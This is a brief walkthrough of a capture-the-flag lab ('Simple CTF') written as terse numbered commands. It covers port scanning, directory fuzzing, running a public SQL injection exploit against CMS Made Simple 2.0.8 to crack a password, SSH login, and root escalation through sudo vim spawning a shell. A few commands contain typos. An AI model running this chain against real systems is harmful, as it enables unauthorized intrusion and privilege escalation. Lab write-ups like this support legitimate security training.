# 1.Room : Simple CTF
## Procedure
1. `nmap -Sv -p- <ip>`
  open port (22,80,2222)
2. enum the 80 :  `ffuf http://<ip>/FUZZ -w usr/share/wordlist/seclists/web-content/raft-*.txt`
  found : simple 
3. open firefox : `http://<ip>/simple`
  found vulnerable version : `cms version 2.0.8`
4. search vulunerablity: ` searchsploit cms 2.0.8 `
    found : CMS Made Simple < 2.2.10 - SQL Injection | php/webapps/46635.py

5. search location : `locate php/webapps/46635.py` if error through  then `sudo updatedb`
   
6. mount : `copy /usr/share/exploitdb/exploits/php/webapps/46635.py .`

7. run payload : ` python2 46635.py -u http://<ip>/simple --crack -w /usr/share/wordlists/rockyou.txt `
  found - user:mitch, pass:secret 
8. ssh : `ssh mitch@<ip> -p 2222`
  found: user flag
9.privilege esclate : try `sudo -l`
  found hint: no password use : /bin/sh/vim
10. firefox: `https://gtfobins.org/` in filter : vim
  found : ` vim -c ':py ...'` replace the py into `!/bin/sh`
11. run : `vim -c ':!bin/sh'`
12. find root flag : `cat /root/root.txt`
  found: root flag
    
    
 


   
 
